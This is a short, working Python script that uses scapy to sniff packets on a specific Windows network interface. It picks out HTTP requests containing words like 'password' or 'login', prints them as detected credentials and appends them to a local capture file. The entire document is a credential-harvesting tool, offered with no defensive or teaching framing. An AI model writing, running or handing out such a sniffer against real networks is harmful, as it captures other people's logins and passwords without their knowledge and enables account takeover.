from scapy.all import sniff, Raw

KEYWORDS = ["username", "user", "login", "password", "pass", "pwd"]

def detect_credentials(payload):
    payload_lower = payload.lower()
    for keyword in KEYWORDS:
        if keyword in payload_lower:
            return True
    return False

def process_packet(packet):
    if packet.haslayer(Raw):
        try:
            payload = packet[Raw].load.decode(errors="ignore")

            if "POST" in payload or "GET" in payload:
                if detect_credentials(payload):

                    print("\n🚨 [CREDENTIALS DETECTED]")
                    print(payload)
                    print("=" * 50)

                    # 🔥 Save to file
                    with open("captured_credentials.txt", "a") as f:
                        f.write(payload)
                        f.write("\n" + "="*50 + "\n")

        except:
            pass

sniff(
    iface=r"\Device\NPF_{8A8F4AE9-3D25-467B-85AB-D9C719976C33}",
    prn=process_packet,
    store=False
)